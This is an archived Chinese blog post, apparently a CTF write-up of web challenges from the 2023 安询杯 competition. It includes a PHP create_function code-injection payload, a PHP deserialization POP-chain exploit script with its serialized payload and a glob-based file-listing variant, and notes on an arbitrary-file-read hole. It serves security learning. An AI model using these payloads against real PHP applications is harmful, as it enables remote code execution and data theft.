---
title: 2023安询杯
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2023/12/24/2023%E5%AE%89%E8%AF%A2%E6%9D%AF
published_at: '2023-12-23'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 2023安询杯 这次比赛收获的了第20名，最后队友差一点点出最后两道re，不然说不定就能搞到奖金了。。。。 比赛的质量很高，难度也还好，学到了不少的东西 what’s my name打开给了php源码 12345678910111213141516171819<?php
  highlight_file(__file__)...
license: 版权归原作者所有
content_hash: sha256:77bb05a1e4b3609d7dfa7d4d9695a5a27f6d46c82a38730e74d5395673f4ec57
---

> **原文标题**：2023安询杯
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2023/12/24/2023%E5%AE%89%E8%AF%A2%E6%9D%AF>
> **发布日期**：2023-12-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 这次比赛收获的了第20名，最后队友差一点点出最后两道re，不然说不定就能搞到奖金了。。。。
>
> 比赛的质量很高，难度也还好，学到了不少的东西

## what’s my name

打开给了php源码

```php
<?php
highlight_file(__file__);
$d0g3=$_GET['d0g3'];
$name=$_GET['name'];
if(preg_match('/^(?:.{5})*include/',$d0g3)){
    $sorter='strnatcasecmp';
    $miao = create_function('$a,$b', 'return "ln($a) + ln($b) = " . log($a * $b);');
    if(strlen($d0g3)==substr($miao, -2)&&$name===$miao){
        $sort_function = ' return 1 * ' . $sorter . '($a["' . $d0g3 . '"], $b["' . $d0g3 . '"]);';
        @$miao=create_function('$a, $b', $sort_function);
    }
    else{
        echo('Is That My Name?');
    }
}
else{
    echo("YOU Do Not Know What is My Name!");
}
?>
```

这边有好多的小trick，速速学习

### preg_match(‘/^(?:.{5})*include/‘,$d0g3)

这里是循环匹配5次，匹配include这个字符串，过这个if要求在$dog3的前5个字符内必须出现include这个字符串

### create_function匿名函数创建

适用范围

```
PHP 4> = 4.0.1，PHP 5，PHP 7
```

这个函数可以根据传入的参数创建匿名函数，返回其函数的名称

```
create_function(string $args,string $code)
string $args 声明的函数变量部分
string $code 执行的方法代码部分
```

下面是一个代码示例

```php
<?php
$test=create_function('$a, $b', 'return "$a + $b = " . ($a + $b);');
echo $test;
echo "\n";
echo ($test(1,2));
```

![image-20231224104254264](./images/01.webp)

可以看到创建的匿名函数叫做（null）lambda_1，前面带有一个不可见字符

这里创建了一个这样的函数

```php
function test1($a,$b){
    return "$a + $b = " . ($a + $b);
}
```

当我们创建更多的匿名函数的时候，函数的名字就会发生变化

![image-20231224105713689](./images/02.webp)

可以看到后面的数字大小发生了变化

所以strlen($d0g3)==substr($miao, -2)这里只要计算出我们注入$dog3的长度大小，然后访问网页一定次数，

代码会不断创建匿名函数，$miao后面的东西就会发生自增，然后就可以过这个if，

后面那个name就只要是字符串长度的大小加上（null）lambda_前缀就可以了。

### create_function注入

假设我们有一个这样代码

```php
$test='echo  '.$a.'test'.$id.";";
$f1 = create_function('$a',$str2);
```

我们如果能控制test的值，我们就可以造成一个注入

假设拼接时候我拼接的内容是这样的

```
$test=;};phpinfo();//
```

这里闭合了前面的func的}，然后自己写上了恶意的注入语句，然后完成了rce

```php
function func($a){
  echo $a . 'test';}
 phpinfo();//' . ';'
}
```

实例

![image-20231224142615444](./images/03.webp)

这里就简单了，直接注入就好，注意记录长度修改后面那个lambol_的值

![image-20231224142740826](./images/04.webp)

## easy_unserialize

感觉我是非预期

源码

```php
<?php
error_reporting(0);
show_source(__FILE__);
class Good{
    public $g1;
    private $gg2;

    public function __construct($ggg3)
    {
        $this->gg2 = $ggg3;
    }
    public function __isset($arg1)
    {
        echo("isset");
        if(!preg_match("/a-zA-Z0-9~-=!\^\+\(\)/",$this->gg2))
        {
            if ($this->gg2)
            {
                $this->g1->g1=666;
            }
        }else{
            die("No");
        }
    }
}
class Luck{
    public $l1;
    public $ll2;
    private $md5;
    public $lll3;
    public function __construct($a)
    {
        $this->md5 = $a;
    }
    public function __toString()
    {
        $new = $this->l1;
        return $new();
    }
    public function __get($arg1)
    {
        echo("__get");
        $this->ll2->ll2('b2');
    }

    public function __unset($arg1)
    {
        echo("__unset");
        if(md5(md5($this->md5)) == 666)
        {
            if(empty($this->lll3->lll3)){
                echo "There is noting";
            }
        }
    }
}
class To{
    public $t1;
    public $tt2;
    public $arg1;
    public function  __call($arg1,$arg2)
    {
        if(urldecode($this->arg1)===base64_decode($this->arg1))
        {
            echo $this->t1;
        }
    }
    public function __set($arg1,$arg2)
    {
        if($this->tt2->tt2)
        {
            echo "what are you doing?";
        }
    }
}
class You{
    public $y1;
    public function __wakeup()
    {
        unset($this->y1->y1);
        echo("end");
    }
}
class Flag{
    public function __invoke()
    {
        echo "May be you can get what you want here";
        array_walk($this, function ($one, $two) {
            $three = new $two($one);
            foreach($three as $tmp){
                echo ($tmp.'<br>');
            }
        });
    }
}

unserialize($_POST['D0g3']);
```

链子是__wakeup=》__unset=》md5触发__toString=》直接phpinfo就好了

```php
<?php
error_reporting(0);
class Good{
    public $g1;
    public $gg2;
}
class Luck{
    public $l1;
    public $ll2;
    public $md5;
    public $lll3;
}
class To{
    public $t1;
    public $tt2;
    public $arg1;

}
class You{
    public $y1;

}
class Flag{

}
$payload=new You();
$payload->y1=new Luck();
$payload->y1->md5=new Luck();
$payload->y1->md5->l1="phpinfo";
echo serialize($payload);
#D0g3=O:3:"You":1:{s:2:"y1";O:4:"Luck":4:{s:2:"l1";N;s:3:"ll2";N;s:3:"md5";O:4:"Luck":4:{s:2:"l1";s:7:"phpinfo";s:3:"ll2";N;s:3:"md5";N;s:4:"lll3";N;}s:4:"lll3";N;}}
```

也可以用glob去读取flag

```php
<?php
error_reporting(0);
class Good{
    public $g1;
    public $gg2;

}
class Luck{
    public $l1;
    public $ll2;
    public $md5;
    public $lll3;

}

class To{
    public $t1;
    public $tt2;
    public $arg1;

}
class You{
    public $y1;

}
class Flag{
    public $DirectoryIterator='glob:///F*';

}
$payload=new You();
$payload->y1=new Luck();
$payload->y1->md5=new Luck();
$payload->y1->md5->l1=new Flag();

echo serialize($payload);
```

![image-20231224143629219](./images/05.webp)

## swagger_doc(没做出)

给了一个swagger接口的页面，简单测试下存在任意文件读取

![image-20231224144050813](./images/06.webp)

```py
#coding=gbk
import json
from flask import Flask, request,  jsonify,send_file,render_template_string
import jwt
import requests
from functools import wraps
from datetime import datetime
import os

app = Flask(__name__)
app.config['TEMPLATES_RELOAD']=True

app.config['SECRET_KEY'] = 'fake_flag'
current_time = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
response0 = {
    'code': 0,
    'message': 'failed',
    'result': None
}
response1={
    'code': 1,
    'message': 'success',
    'result': current_time
}

response2 = {
    'code': 2,
    'message': 'Invalid request parameters',
    'result': None
}

def auth(func):
    @wraps(func)
    def decorated(*args, **kwargs):
        token = request.cookies.get('token')
        if not token:
            return 'Invalid token', 401
        try:
            payload = jwt.decode(token, app.config['SECRET_KEY'], algorithms=['HS256'])
            if payload['username'] == User.username and payload['password'] == User.password:
                return func(*args, **kwargs)
            else:
                return 'Invalid token', 401
        except:
            return 'Something error?', 500

    return decorated

@app.route('/',methods=['GET'])
def index():
    return send_file('api-docs.json', mimetype='application/json;charset=utf-8')

@app.route('/api-base/v0/register', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        username = request.json['username']
        password = request.json['password']
        User.setUser(username,password)
        token = jwt.encode({'username': username, 'password': password}, app.config['SECRET_KEY'], algorithm='HS256')
        User.setToken(token)
        return jsonify(response1)

    return jsonify(response2),400

@app.route('/api-base/v0/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.json['username']
        password = request.json['password']
        try:
            token = User.token
            payload = jwt.decode(token, app.config['SECRET_KEY'], algorithms=['HS256'])
            if payload['username'] == username and payload['password'] == password:
                response = jsonify(response1)
                response.set_cookie('token', token)
                return response
            else:
                return jsonify(response0), 401
        except jwt.ExpiredSignatureError:
            return 'Invalid token', 401
        except jwt.InvalidTokenError:
            return 'Invalid token', 401

    return jsonify(response2), 400

@app.route('/api-base/v0/update', methods=['POST', 'GET'])
@auth
def update_password():
    try:
        if request.method == 'POST':
            try:
                new_password = request.get_json()
                if new_password:

                    update(new_password, User)

                    updated_token = jwt.encode({'username': User.username, 'password': User.password},
                                               app.config['SECRET_KEY'], algorithm='HS256')
                    User.token = updated_token
                    response = jsonify(response1)
                    response.set_cookie('token',updated_token)
                    return response
                else:
                    return jsonify(response0), 401
            except:
                return "Something error?",505
        else:
            return jsonify(response2), 400

    except jwt.ExpiredSignatureError:
        return 'Invalid token', 401
    except jwt.InvalidTokenError:
        return 'Invalid token', 401

def update(src, dst):
    if hasattr(dst, '__getitem__'):
        for key in src:
            if isinstance(src[key], dict):
                 if key in dst and isinstance(src[key], dict):
                    update(src[key], dst[key])
                 else:
                     dst[key] = src[key]
            else:
                dst[key] = src[key]
    else:
        for key, value in src.items() :
            if hasattr(dst,key) and isinstance(value, dict):
                update(value,getattr(dst, key))
            else:
                setattr(dst, key, value)

@app.route('/api-base/v0/logout')
def logout():
    response = jsonify({'message': 'Logout successful!'})
    response.delete_cookie('token')
    return response

@app.route('/api-base/v0/search', methods=['POST','GET'])
@auth
def api():
    if request.args.get('file'):
        try:
            if request.args.get('id'):
                id = request.args.get('id')
            else:
                id = ''
            data = requests.get("http://127.0.0.1:8899/v2/users?file=" + request.args.get('file') + '&id=' + id)
            if data.status_code != 200:
                return data.status_code

            if request.args.get('type') == "text":
                return render_template_string(data.text)
            else:
                return jsonify(json.loads(data.text))
        except jwt.ExpiredSignatureError:
            return 'Invalid token', 401
        except jwt.InvalidTokenError:
            return 'Invalid token', 401
        except Exception:
            return 'something error?'
    else:
        return jsonify(response2)

class MemUser:
    def setUser(self, username, password):
        self.username = username
        self.password = password

    def setToken(self, token):
        self.token = token

    def __init__(self):
        self.username="admin"
        self.password="password"
        self.token=jwt.encode({'username': self.username, 'password': self.password}, app.config['SECRET_KEY'], algorithm='HS256')

if __name__ == '__main__':
    User = MemUser()
    app.run(host='0.0.0.0')
```

这就是我读取到的源码

看到

```
data = requests.get("http://127.0.0.1:8899/v2/users?file=" + request.args.get('file') + '&id=' + id)
```

猜测能不能用requests打ssrf？

看到boogipop师傅做出了本地

考虑的是python的原型链污染，

> 大佬还是厉害，贴一下吧
>
> <https://boogipop.com/2023/12/24/%E7%AC%AC%E5%85%AD%E5%B1%8A%E5%AE%89%E6%B4%B5%E6%9D%AF%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E6%8C%91%E6%88%98%E8%B5%9B%20Writeup/#swagger-doc%EF%BC%88%E6%9C%AA%E8%A7%A3%E5%87%BA%EF%BC%89>

## ezjava

做到时候想到了是cb链打psql，但是链子断了，就没细看

看到的是用treemap去打，不会了，歇逼

> 还得学，歇逼了
